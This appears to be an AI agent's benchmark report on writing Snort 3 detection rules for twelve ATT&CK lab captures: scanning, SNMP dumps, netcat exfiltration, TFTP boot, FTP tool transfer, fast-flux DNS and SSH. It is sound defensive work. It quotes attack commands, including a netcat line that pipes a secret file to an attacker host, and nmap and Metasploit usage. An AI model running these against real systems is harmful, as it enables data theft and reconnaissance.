# snort-G4 — issue #91 batch-3 RE-RUN, group G4 (Snort 3), blind rule writing

Engine: Snort 3.7.3.0 (`INFO image snort-rule-generator/snort:3.7.3.0 7a0cabd7a93c 3.7.3.0`), run on the DGX through `$SRG/skills/snort-rule-generator/scripts/{snort.sh,test_rule.sh}` (SRG = `~/workspace/montimage-projects/srg-attack-us26-b3r`, commit b2b91ce), checksum mode none (the wrapper default). Skill: improved `snort-rule-generator` (v1.10.0), run unattended.

## Result

**Status: PARTIAL** for the group. 8 rule files (10 alerting rules, plus flowbits helper 1093601) cover 8 of the 12 captures; 4 SSH captures get no rule (no content signal in encrypted SSH). 7 files gate `RESULT PASS` with the 12 default-set scenarios attached or excluded per the skill's table (decided before the first run). The fast-flux rule 1093620 (heuristic, class dns-heuristic) fires 6 times on the `dns-cdn` look-alike, so per the skill it ran with `dns-cdn` as `--extra` and is at most PARTIAL. The profile runs show the lab traces need `-k none` (checksum mode none) at evaluation.

| Capture | Rules (sid) | Strength | Attack alerts (lab trace) | Own benign | 12 default scenarios | Gate |
|---|---|---|---|---|---|---|
| T1018-Remote_System_Discovery-TCP | 1093590 | signature | nmap-scan 80 | scan-benign 0 | 9 attached: 0; tls-retry-reset, tls-retry-reset-nat, internet-scan excluded (--extra): 0 | RESULT PASS |
| T1602.001-Data_from_Configuration_Repository-SNMP | 1093595 | signature | snmp-enum 4 | snmp-nms 0, snmp-nms-public 0 | 12 attached: 0 | RESULT PASS |
| T1011-Exfiltration_Over_Other_Network_Medium-TCP | 1093600 (+ helper 1093601) | heuristic | nc-exfil 1 | http-8080 0 | 12 attached: 0 | RESULT PASS |
| T1542.005-Pre-OS_Boot-TFTP | 1093605 | policy | tftp-os-image 1, tftp-os-upload 1 | tftp-config 0 | 12 attached: 0 | RESULT PASS |
| T1105-Ingress_Tool_Transfer-FTP | 1093610, 1093611 | signature; 1093611 policy (file-download-policy) | ftp-c2-download 1 + 1 | ftp-benign 0 | 12 attached: 0 | RESULT PASS |
| T1570-Lateral_Tool_Transfer-FTP | 1093615, 1093616 | policy; class file-download-policy | ftp-lateral-upload 1 (1093615), ftp-lateral-download 1 (1093616) | ftp-benign 0 | 11 attached: 0; http-exe-download --extra: 0 | RESULT PASS |
| T1568.001-Dynamic_Resolution-DNS | 1093620 | heuristic; class dns-heuristic | dns-fastflux 15 | dns-benign 0 | 10 attached: 0; dns excluded (--extra): 0; **dns-cdn: 6** (iter-1 FAIL, iter-2 --extra) | RESULT PASS with dns-cdn as --extra: PARTIAL |
| T1200-Hardware_Additions-SSH | 1093625 | presence-only | ssh-hw-addition 1 | ssh-benign 0, scp-benign 0 | 12 attached: 0 | RESULT PASS |
| T1021.004-Remote_Services-SSH | — | no rule | — | — | — | — |
| T1001.002-Data_Obfuscation-SSH | — | no rule | — | — | — | — |
| T1599.001-Network_Boundary_Bridging-SSH1 | — | no rule | — | — | — | — |
| T1599.001-Network_Boundary_Bridging-SSH2 | — | no rule | — | — | — | — |

Cross-trace negatives (all `--extra`, every rule file): every other G4 lab trace (24 in all), and the 20 batch-2 real traces (samba-ad 7, forced-auth 9, loic 4). The only non-zero counts are the expected cross-fires: 1093611 on `ftp-lateral-download` (1) and 1093616 on `ftp-c2-download` (1), the same event (an executable RETR) in the other FTP capture. Everything else: 0.

## Fairness statement

- **Given:** the 12 G4 capture metadata lines in the task, the technique ids, the G4 lab README (`examples/2026-12-06-attack-us26-batch3-rerun/lab/shared/G4/README.md`) and the lab traces it describes.
- **Looked at:** the improved skill (SKILL.md, references/attack-signal.md, lab-traffic.md, final-report.md, rule-syntax.md, feasibility.md excerpts), `test_rule.sh`, `snort.sh`, `srg_docker.sh` and `check_attack_signal.py` help/code, batch-2's `rulegen/snort-G1.md` headings only (for the report layout), public sources fetched in this run (listed per rule), and alert counts on the lab, benign-noise, look-alike and batch-2 traces.
- **Not touched:** anything under `~/datasets/`, any US26 or CSE-CIC-IDS2018 pcap/CSV, the paper's per-technique results, any earlier batch-3 rule/report/result (`examples/2026-12-06-attack-us26-batch3/{rules,mmt-rules,rules-suricata,rulegen,evidence,report.md}`), `examples/2026-12-06-engine-limits-us26/`, the plugin generator's `docs/use-cases/us26-batch3/`, GitHub issues, and other writers' work dirs and rule files of this re-run. Nothing was opened by accident.

## Unattended design decisions (each gate took the recommended answer)

1. Protocol column wins: T1018 targets TCP (the `nmap-scan` mode); the ARP-only `nmap-sweep` mode is not targeted (Snort rules cannot match ARP) and ran as `--extra` (0 alerts).
2. T1105/T1570: control-channel file-name rules (policy) rather than MZ on the data channel, because the lab executables are inert MZ stubs without a PE header and the file name is seen on every FTP server; for T1105 a Metasploit-specific reply string is the signature rule.
3. T1011: netcat sends raw data, so the signal is "non-HTTP bulk data on the HTTP-alternate port 8080" (heuristic), with a flowbits helper so later segments of an HTTP connection never fire.
4. T1542.005: policy rule on TFTP RRQ/WRQ of a `.bin` image in octet mode (both lab modes); no allow-list of TFTP servers exists to tell a rogue server apart.
5. T1568.001: dns-heuristic with TTL <= 600 (source value, not the lab's 30), ANCOUNT >= 5, first answer an A record on the query name (no CNAME). Decided before any run; not retuned after `dns-cdn` alerted.
6. SSH captures: only T1200 gets a rule (Dropbear banner, presence-only); the other four have no rule (below). A presence-only "any SSH session" rule was rejected because it fires on the captures' own SSH benign traces.
7. Benign set: attach/exclude per the lab-traffic table, decided before the first gate run (see table above). HOME_NET/EXTERNAL_NET are not used by any rule (all `any`), so the HOME_NET 198.51.100.160/28 note does not apply.

## Lab method and provenance

- No new traces were generated: the batch-3 G4 lab traces cover every targeted mode. Nothing was written to `lab/snort/G4/`.
- Attack and own-benign traces: `~/experiments/attack-us26-b3/labs/G4/attack-us26-b3-g4-<lab>/out/<mode>.pcap` (cyberlab v1.8.0, real nmap 7.94, net-snmp 5.9.4 agent, netcat-openbsd 1.226, tftp-hpa 5.2, vsftpd 3.0.5, BIND 9.18.39, OpenSSH 9.6p1, Dropbear 2022.83; reimplementations: Metasploit `snmp_enum` client and `auxiliary/server/ftp` server, from Metasploit 6.4.0 source). `test_rule.sh` checked each sidecar and verify.json (`PASS provenance ... lab capture, sha256 ... matches, cyberlab verify N check(s) ok`).
- sha256 prefixes: nmap-scan 5f91ee7b2d2d, nmap-sweep e5517036b944, scan-benign 3717f00d6f43, snmp-enum b1e74242f29d, snmp-nms a66be10836cb, snmp-nms-public 46f6fbbfa0f8, nc-exfil aa1effce0dba, http-8080 09026f10310c, tftp-os-image 53757fbeb203, tftp-os-upload c194c1d03353, tftp-config 8bf06f959878, ftp-c2-download 8cbf359a84da, ftp-lateral-upload 25d9d36a8d9e, ftp-lateral-download b2705304d26c, ftp-benign ece2011d2938, dns-fastflux f64946f956ac, dns-benign 909dddc65b9f, ssh-hw-addition 9aa42f128b70, ssh-benign 45344c6adf6f, scp-benign 76845c429372, ssh-session 872773876da5, scp-stego-jpg 4bab75394de3, ssh-iptables-1 fd1391dd4072, ssh-iptables-2 9da421302f7e.
- Default benign set: 8 benign-noise scenarios from `~/experiments/attack-us26-b2/refresh/labs/benign-noise/out/` (win-keepalive 147da406c508, tls-retry-reset b1d3d022d854, tls-retry-reset-nat 9ca2a98ae898, browser-cdn-burst 78de9bf19e02, dns 1d113e5ef945, rdp c78cfbf63541, smb c92490b5f4f9, internet-scan 9d7d5bc3b8e4; the lab dir copy, which has the verify.json `test_rule.sh` needs; same files as `traces/benign-noise/`) and 4 look-alikes from `~/experiments/attack-us26-b3r/traces/benign-lookalikes/` (dns-cdn 2c8715dff03d, rdp-tls a049bfbd09f0, tls-nosni 1be8ccb3501b, http-exe-download 6ca344f31951), all `lab capture` with cyberlab verify ok.
- Evidence on the DGX: `~/experiments/attack-us26-b3r/rulegen/snort-G4/evidence/<sid>/{iter-1,iter-2,profiles}/` (summary.txt with sha256 of rule and traces, lint.log, alerts per trace) and logs in `.../snort-G4/logs/`. Rule files on the DGX match the worktree copies.
- Profiles (`--profiles rule-test`, own lab traces only, profiled copies already in each lab's `out/profiles/`): every rule RESULT PASS. Every attack trace except `nmap-scan` gives 0 alerts in Snort's default `-k all` mode and the full count with `-k none` (the lab traces carry offloaded checksums; `nmap-scan` gives 80 in both modes, and only its `checksum-bad` copy drops to 0 under `-k all`): **the evaluation must use checksum mode none.**

## Rules by strength

| Rule | Strength | Class | Look-alike scenarios | Look-alike estimate |
|---|---|---|---|---|
| 1093590 | signature | — | dns-cdn 0, rdp-tls 0, tls-nosni 0, http-exe-download 0 (all --benign) | — |
| 1093595 | signature | — | dns-cdn 0, rdp-tls 0, tls-nosni 0, http-exe-download 0 (all --benign) | — |
| 1093610 | signature | — | dns-cdn 0, rdp-tls 0, tls-nosni 0, http-exe-download 0 (all --benign) | — |
| 1093600 | heuristic | — | dns-cdn 0, rdp-tls 0, tls-nosni 0, http-exe-download 0 (all --benign) | Any non-HTTP client protocol on TCP 8080 that sends 256+ bytes first: TLS on 8080 (admin consoles, Tomcat/Jenkins HTTPS), JDWP/AJP-like or custom app protocols. On a network with HTTPS-on-8080 services, roughly one alert per TLS connection to them; zero where 8080 carries only plain HTTP. |
| 1093620 | heuristic | dns-heuristic | dns-cdn 6 alerts (--extra after iter-1 FAIL); rdp-tls 0, tls-nosni 0, http-exe-download 0 (--benign); dns scenario excluded, 0 (--extra) | CDN and round-robin names answered with 5+ A records on the query name and TTL <= 600: the dns-cdn scenario fires on 6 of its answers. On a real resolver this is many answers per hour (large sites and CDNs without CNAME chains); the rule needs a domain allow-list or a rotation check outside Snort. |
| 1093625 | presence-only | — | dns-cdn 0, rdp-tls 0, tls-nosni 0, http-exe-download 0 (all --benign) | Every SSH session to a Dropbear server: home routers, OpenWrt/IoT devices, some NAS and switches. On an office LAN with managed switches that run Dropbear, a few alerts per admin login; on a server-only network, near zero. |
| 1093605 | policy | — | dns-cdn 0, rdp-tls 0, tls-nosni 0, http-exe-download 0 (all --benign) | — (every alert is a real image transfer; base rate = planned firmware loads) |
| 1093611 | policy | file-download-policy | http-exe-download 0 (--benign, HTTP not FTP) | — (base rate: executable downloads over FTP) |
| 1093615 | policy | file-download-policy | http-exe-download 0 (--extra, base rate); dns-cdn 0, rdp-tls 0, tls-nosni 0 (--benign) | — (base rate: executable uploads/downloads over FTP) |
| 1093616 | policy | file-download-policy | http-exe-download 0 (--extra, base rate) | — |

## How the attack works and how the rule detects it

### Rule 1093590 — T1018 Remote System Discovery (nmap SYN scan)

**Attack.** The attacker runs nmap from a foothold host against another host (here `nmap -sS -sV --version-light --top-ports 100`). nmap sends a raw TCP SYN to each port, reads SYN/ACK (open) or RST (closed) and never completes the handshake; -sV then connects to the open ports. The output is the list of reachable systems and their services.

**Signal.** TCP, attacker to target: SYN packets with no payload, ACK number 0 and a TCP window of exactly 1024, at least 20 from one source within 10 s. The window is a constant of nmap's raw-packet builder (`tcpip.cc` line 606 sets 1024 when the caller passes 0, which the SYN scan engine does). Real OS stacks open connections with windows of 29200-65535, so a burst of window-1024 SYNs is the scanner, not a client.

**Rule logic.** `alert tcp any any -> any any`, `flow:stateless`, `flags:S,12` (SYN only, ECN bits ignored), `ack:0`, `window:1024`, `dsize:0`, `detection_filter:track by_src, count 20, seconds 10`. No payload buffer.

**Look-alikes.** Other raw-packet scanners that reuse window 1024 (masscan, some vulnerability scanners) also fire, which is the same technique family. A single crafted SYN or a few retries do not (count 20). `internet-scan` and the two `tls-retry-reset` scenarios are excluded by the skill's table for scan rules and were run as `--extra`.

**Evasions.** nmap `--win`/`-S` options, `-sT` connect scans (OS stack, normal window), slow scans under 20 SYNs per 10 s (`-T0/-T1`, `--scan-delay`), and ARP-only host discovery (`-sn` on a LAN, the `nmap-sweep` trace) are missed. Decoys (`-D`) still fire, by decoy source.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1018/ — Remote System Discovery: adversaries list other systems on the network (fetched with fetch_intel.py)
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-scan.rules — ET SCAN NMAP -sS window 1024 (sid 2009582, ships commented out): SYN, ack 0, window 1024

**References.**
- ATT&CK: T1018 https://attack.mitre.org/techniques/T1018/ — Remote System Discovery; T1046 https://attack.mitre.org/techniques/T1046/ — Network Service Discovery
- CVE: none found — searched: attack.mitre.org T1018 and T1046 pages, ET open emerging-scan.rules (a scan exploits no vulnerability)

### Rule 1093595 — T1602.001 SNMP MIB dump (Metasploit snmp_enum)

**Attack.** The attacker runs Metasploit `auxiliary/scanner/snmp/snmp_enum` with a read community (default `public`, SNMPv1). The module issues GetRequests for the system group, then walks tables (interfaces, routes, TCP/UDP listeners, installed software) to dump the device's configuration repository.

**Signal.** SNMP over UDP to port 161, client to agent: a GetNextRequest PDU (BER tag 0xA1) that carries the ifTable columns ifIndex, ifDescr, ifPhysAddress and ifType (1.3.6.1.2.1.2.2.1.1, .2, .6, .3) in that order in one request. snmp_enum passes all nine interface columns to one `walk`, and the Ruby SNMP manager walks them with one GetNext per row carrying every column (`manager.rb` line 435). snmpwalk and NMS pollers walk one column at a time, use GetBulk, or GET known instances, so this column set and order in one GetNext is the module's fingerprint.

**Rule logic.** `alert udp any any -> any 161`; `content:"|A1|"` then the four OID prefixes (`|2B 06 01 02 01 02 02 01 01|`, `...02|`, `...06|`, `...03|`) each with `distance 0`. Matches the first walk request and every following row of the walk.

**Look-alikes.** An NMS that walks the interface table with several columns per GetNext in this order would fire; the hard negative `snmp-nms-public` (v1 public GETs) and the v2c poller do not. The rule does not depend on the community string, so `public` access alone (ET 2101411) does not fire.

**Evasions.** Changing the walk (one column per request, GetBulk with SNMPv2c, other column order), SNMPv3 (encrypted PDUs when privacy is used) and the other snmp_enum branches if the interface walk is skipped are missed.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1602/001/ — SNMP (MIB Dump): adversaries mine the MIB over SNMP
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-snmp.rules — GPL SNMP public access udp (sid 2101411): community "public" to UDP 161

**References.**
- ATT&CK: T1602.001 https://attack.mitre.org/techniques/T1602/001/ — Data from Configuration Repository: SNMP (MIB Dump)
- CVE: none found — searched: attack.mitre.org T1602.001, ET open emerging-snmp.rules (the module abuses a configured read community, no vulnerability)

### Rules 1093600 and 1093601 — T1011 exfiltration with netcat to TCP 8080

**Attack.** From a compromised host the attacker pipes a file into netcat (`nc -N <attacker> 8080 < secret.txt`); the attacker's `nc -l -p 8080` writes it to disk. The bytes go raw, with no application protocol, over a port that firewalls usually allow because it carries HTTP.

**Signal.** TCP to port 8080, client to server: a segment of 256 bytes or more whose first bytes are not an HTTP method followed by a space, on a connection where no earlier client segment started with an HTTP method. Port 8080 is the HTTP-alternate port; HTTP clients always open with a request line (RFC 9110 section 9), so a bulk upload that starts with arbitrary bytes is a different protocol on a web port.

**Rule logic.** Helper 1093601 (`flowbits:noalert`) sets `srg.g4.http8080` on any client segment that starts with `GET|POST|HEAD|PUT|DELETE|OPTIONS|CONNECT|PATCH|TRACE|PROPFIND `. Rule 1093600: `alert tcp any any -> any 8080`, `flow:to_server,established`, `dsize:>=256`, `flowbits:isnotset,srg.g4.http8080`, `pcre:"/^(?!(GET|...|PROPFIND) )/"`.

**Look-alikes.** Non-HTTP services on 8080 (some management consoles, custom TCP apps, TLS on 8080: a ClientHello is over 256 bytes and starts 0x16) fire; plain HTTP on 8080 does not (0 on `http-8080`). HTTPS on 8080 is the main look-alike in a real network.

**Evasions.** Another port, data under 256 bytes per segment, data prefixed with a fake request line (`POST / ` then raw bytes), TLS-wrapped netcat (ncat --ssl) on another port, or exfiltration over a real non-Ethernet medium (the ATT&CK sense of T1011) are missed.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1011/ — Exfiltration Over Other Network Medium
- Detection: none found — searched: ET open emerging-scan/ftp/snmp/dns/tftp/info rules for netcat and 8080 raw-data rules

**References.**
- ATT&CK: T1011 https://attack.mitre.org/techniques/T1011/ — Exfiltration Over Other Network Medium
- CVE: none found — searched: attack.mitre.org T1011 (no vulnerability involved)

### Rule 1093605 — T1542.005 TFTP boot of a modified OS image

**Attack.** The attacker changes a network device's boot settings to netboot from an attacker-controlled TFTP server, then serves (or first uploads) a modified OS image; the device loads it at the next reload and the backdoor persists below the configuration.

**Signal.** TFTP over UDP 69: a read request (opcode 1) or write request (opcode 2) whose file name ends in `.bin` and whose mode is `octet`. Device OS images are binary `.bin` files moved in octet mode; ordinary TFTP use (configuration pulls, phone provisioning) moves text in netascii or files with other suffixes.

**Rule logic.** `alert udp any any -> any 69`; `content:"|00|",depth 1`; `content:".bin|00|",nocase` (fast pattern); `pcre:"/^\x00[\x01\x02][^\x00]{1,255}\.bin\x00octet\x00/i"`. One alert per transfer request.

**Look-alikes.** Every legitimate image load or backup over TFTP (planned upgrades, PXE/bootloader images named *.bin) fires: it is a policy rule, and its alerts are real image transfers. Telling a rogue server apart needs an allow-list of TFTP servers (HOME_NET/IP lists), not available in this lab.

**Evasions.** Other suffixes (`.img`, `.pkg`, `.SPA`), netascii mode, HTTP/SCP/FTP image transfer, and TFTP on a port other than 69 are missed. DATA packets are not inspected.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1542/005/ — TFTP Boot: load an unauthorized network device OS from a TFTP server
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-tftp.rules — GPL TFTP Put (sid 2100518): any TFTP write request

**References.**
- ATT&CK: T1542.005 https://attack.mitre.org/techniques/T1542/005/ — Pre-OS Boot: TFTP Boot
- CVE: none found — searched: attack.mitre.org T1542.005, ET open emerging-tftp.rules

### Rules 1093610 and 1093611 — T1105 Ingress Tool Transfer over FTP (Metasploit FTP server)

**Attack.** The attacker hosts tools on a Metasploit `auxiliary/server/ftp` server; the compromised host logs in with an FTP client and downloads the tool (`RETR tool.exe`) over a passive data connection.

**Signal.** 1093610: FTP control channel, server to client, the reply `331 User name okay, need password...` followed by CRLF, verbatim from Metasploit's FtpServer mixin (`ftp_server.rb` line 87). RFC 959 words this reply "need password." and vsftpd says "Please specify the password.", so the trailing "..." is the Metasploit-specific part. 1093611 (policy): client to server, `RETR` of a file named *.exe/.dll/.scr/.msi/.ps1/.bat.

**Rule logic.** 1093610: `alert tcp any any -> any any`, `flow:to_client,established`, `content:"331 User name okay, need password...|0D 0A|",depth 40`. 1093611: `alert tcp any any -> any 21`, `flow:to_server,established`, `content:"RETR ",depth 5,nocase`, `pcre:"/^RETR\s+[^\r\n]*\.(exe|dll|scr|msi|ps1|bat)\r?\n/i"`.

**Look-alikes.** 1093610: an FTP daemon that copies the RFC text and adds "..." would fire; none was found in the lab traces. 1093611 fires on every executable download over FTP, by design (policy): it also fires on the T1570 `ftp-lateral-download` trace, which was passed as `--extra`.

**Evasions.** 1093610 is missed when the server is not Metasploit's (or its text is changed), on FTPS, or on a non-standard reply split across segments. 1093611 misses renamed files (`tool.dat`), FTPS, control channels on ports other than 21, and HTTP/SMB transfers.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer, including over FTP
- Detection: none found — searched: ET open emerging-ftp.rules and emerging-info.rules for Metasploit FTP server strings and executable RETR rules

**References.**
- ATT&CK: T1105 https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer
- CVE: none found — searched: attack.mitre.org T1105 (no vulnerability involved)

### Rules 1093615 and 1093616 — T1570 Lateral Tool Transfer over FTP

**Attack.** Inside the compromised network the attacker copies a tool between hosts over FTP: either uploading it to a peer's FTP service (`STOR lateral_tool.exe`) or pulling it from one (`RETR tool.exe`), then runs it there.

**Signal.** FTP control channel, client to server (port 21): `STOR` (1093615) or `RETR` (1093616) of a file named *.exe/.dll/.scr/.msi/.ps1/.bat. Clear-text FTP transfer of Windows executables between hosts is rare in normal file sharing; the file name is on the wire before the data channel opens.

**Rule logic.** `alert tcp any any -> any 21`, `flow:to_server,established`, `content:"STOR "` or `content:"RETR "` with `depth 5,nocase`, then `pcre:"/^(STOR|RETR)\s+[^\r\n]*\.(exe|dll|scr|msi|ps1|bat)\r?\n/i"`.

**Look-alikes.** Software distribution over FTP (installers, admin scripts) fires by design: policy rules. The `http-exe-download` look-alike (class file-download-policy) ran as `--extra`. 1093616 also fires on the T1105 `ftp-c2-download` trace (passed as `--extra`), since an executable RETR is the same event.

**Evasions.** Renamed files, archives (`.zip`), SMB/SCP/HTTP transfers, FTPS, and control channels on ports other than 21 are missed.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer between compromised systems
- Detection: none found — searched: ET open emerging-ftp.rules and emerging-info.rules for executable STOR/RETR rules

**References.**
- ATT&CK: T1570 https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer
- CVE: none found — searched: attack.mitre.org T1570 (no vulnerability involved)

### Rule 1093620 — T1568.001 Fast Flux DNS

**Attack.** The C2 domain sits in a zone whose authoritative server answers with many A records and a short TTL, rotating the set every few seconds, so the implant reaches C2 through a changing pool of proxies and no single address can be blocked.

**Signal.** DNS over UDP, from port 53: a response (QR bit set) with ANCOUNT 5 or more whose first answer is an A/IN record owned by the query name itself (name pointer `C0 0C`, no CNAME) with TTL 600 s or less. Single-flux zones use TTLs of 180-600 s and several A records per answer (Wikipedia, Fast flux); ordinary names return 1-4 addresses with long TTLs. The lab zone uses TTL 30 and 5 records.

**Rule logic.** `alert udp any 53 -> any any`; `byte_test:2,&,0x8000,2` (response); `byte_test:2,>=,5,6` (ANCOUNT); `content:"|C0 0C 00 01 00 01|",offset 12`; `byte_test:4,<=,600,0,relative` (TTL of that record). Rotation across answers cannot be checked in one Snort rule.

**Look-alikes.** Load-balanced and CDN names that answer with 5+ A records directly on the query name and a short TTL fire (round-robin pools, some CDNs). CDNs answering through a CNAME chain do not. This is the `dns-cdn` look-alike scenario (class dns-heuristic), attached as `--benign`.

**Evasions.** Fewer than 5 records per answer, TTL above 600, answers through a CNAME, DNS over TCP/DoH/DoT, and double-flux NS rotation are missed. Rotation itself is not tested.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1568/001/ — Fast Flux DNS: many IPs per name, short TTLs, round robin
- Detection: https://attack.mitre.org/techniques/T1568/001/ — its detection guidance points at unusually short DNS TTL values on resolved names, correlated with C2-like outbound traffic; https://en.wikipedia.org/wiki/Fast_flux — single-flux TTLs of 180-600 s

**References.**
- ATT&CK: T1568.001 https://attack.mitre.org/techniques/T1568/001/ — Dynamic Resolution: Fast Flux DNS
- CVE: none found — searched: attack.mitre.org T1568.001, ET open emerging-dns.rules

### Rule 1093625 — T1200 Hardware Additions (embedded SSH server)

**Attack.** The attacker plugs a small device into the network (an implant board or a USB-attached computer) that runs its own SSH server, then logs in to it remotely to use it as a foothold. In the lab the added device runs Dropbear and the attacker connects with OpenSSH.

**Signal.** SSH over TCP, server to client: the identification string `SSH-2.0-dropbear` at the start of the server's first segment. Dropbear builds its banner as `"SSH-2.0-dropbear_" DROPBEAR_VERSION` (`sysoptions.h` line 10). Servers and workstations normally run OpenSSH; Dropbear is the SSH server of embedded and implant-class devices, so its banner marks such a device answering on the network.

**Rule logic.** `alert tcp any any -> any any`, `flow:to_client,established`, `content:"SSH-2.0-dropbear",depth 16`. One alert per SSH session to a Dropbear server.

**Look-alikes.** Every legitimate embedded device that runs Dropbear (home routers, OpenWrt, IoT gear, some NAS and switches) fires: it is a presence-only rule. It marks a Dropbear server, not that the device was added. The OpenSSH `ssh-benign` and `scp-benign` sessions stay silent.

**Evasions.** An implant that runs OpenSSH (as a Raspberry Pi usually does) or a Dropbear build with an edited banner is missed, as is an implant that never accepts inbound SSH (it calls out through a reverse tunnel) or uses another protocol. The rule is port-agnostic, so a non-standard SSH port does not evade it.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1200/ — Hardware Additions: adversaries introduce devices into the network
- Detection: none found — searched: ET open emerging-scan/ftp/snmp/dns/tftp/info rules for "dropbear"

**References.**
- ATT&CK: T1200 https://attack.mitre.org/techniques/T1200/ — Hardware Additions
- CVE: none found — searched: attack.mitre.org T1200 (no vulnerability involved)

## No-rule captures

| Capture | Reason |
|---|---|
| T1021.004-Remote_Services-SSH | An SSH login with valid credentials: banner, KEXINIT and the encrypted session look like the `ssh-benign` admin session (same OpenSSH 9.6p1 banners, similar sizes). The only signal is "an SSH session exists" (presence-only), which fires on all benign SSH and on this capture's own benign trace. No defensible single-trace rule. |
| T1001.002-Data_Obfuscation-SSH | The steganographic JPEG travels inside scp over SSH: encrypted, and `scp-stego-jpg` and `scp-benign` differ by under 0.2 kB. Snort cannot see the image. No rule. |
| T1599.001-Network_Boundary_Bridging-SSH1 | iptables/NAT changes typed in an SSH exec channel: encrypted; the wire matches a benign SSH session. No rule. |
| T1599.001-Network_Boundary_Bridging-SSH2 | Same, PTY variant. Detecting the effect (new outbound flows the boundary used to block) needs a baseline, which Snort cannot learn from a trace (feasibility.md, Known limits). No rule. |

## Deviations

- Container label: the task's bare `SRG_DOCKER_LABEL=attack-us26-b3r-snort-g4` is rejected by `srg_docker.sh` (labels must be key=value), so every container carried `attack-us26-b3r-snort-g4=1` plus the skill label; cap `SRG_MAX_CONTAINERS=3`.
- Before the gate runs, scratch rules (sids 1093650-1093659; files `exp1.rules`, `exp2.rules` and outputs `exp/`, `exp2/` remain in the DGX work dir, never in `rules/`) were replayed on `nc-exfil`, `http-8080`, `win-keepalive`, `browser-cdn-burst` and `http-exe-download` to learn how `stream_size` and flowbits behave on HTTP flows. These scenarios gate 1093600 and showed 0 for the final design; the rule logic was not chosen to fit a scenario alert.
- 1093620 iter-1 failed on `dns-cdn` (6 alerts); per the skill it was not retuned and iter-2 ran `dns-cdn` as `--extra` (PARTIAL).
- 1093615 iter-1 first aborted with a usage error (an unexpanded `~` in a scoped `--attack sid=path`); rerun with `$HOME`, not counted as an iteration.
- Multi-rule files carry one `Strength:` header line (checked by the file's leading sid); the T1105 file names its policy companion in a second comment line (`sid 1093611 Strength: policy; class file-download-policy`).
- `.bin` (TFTP image suffix) and the extra Windows suffixes are `lab-only` constants: cisco.com refused automated fetches, so no image-naming page was fetched.
- Profiles ran without `--cyberlab` (no writes into the shared batch-3 lab dirs) and only on each capture's own lab traces.
- `check_attack_signal.py --report rulegen/snort-G4.md --rule <file> --require-strength`: RESULT PASS for 7 files and RESULT PARTIAL for 1093620, with non-gating WARNs on Constants entries that lack a line anchor (rfc9110 PROPFIND note, Microsoft PE page section, Wikipedia section name, the .bin note). Not fixed, to keep the rule files byte-identical to the tested ones. For 1093620 it prints `RESULT PARTIAL` (exit 3): the rule still alerts on its dns-cdn look-alike (6 alerts).
- nmap constants (`tcpip.cc` line 606, `nmap.h` line 163, `scan_engine_raw.cc` line 1212) are cited from nmap `master` as fetched today, not from the 7.94 tag the lab ran; the window-1024 default is long-standing (ET 2009582 dates from 2010).
- An early local `check_attack_signal.py` loop used sid-prefix globs (`109359*.rules` etc.) in the shared `rules/` dir; they match only this writer's sid range.
- No git commands were run; no tests/ registration or regression.sh (benchmark mode, the orchestrator commits).

## Residual risks

- Dataset labelling: unknown — the paper and dataset docs were not opened under the fairness rule; the rules alert on attack packets/sessions.
- 1093600 silence on plain HTTP was shown on requests under 256 bytes (curl on `http-8080`) and the HTTP benign scenarios; larger first requests on 8080 (browsers) rely on the flowbits helper and are UNTESTED on 8080.

- Every rule except 1093590 relies on cleartext; FTPS, DoH and SNMPv3 hide the signal.
- 1093605 and 1093611/1093615/1093616 are policy rules: they fire on legitimate image loads and executable transfers.
- 1093625 marks a Dropbear server, not an added device; an OpenSSH implant is missed.
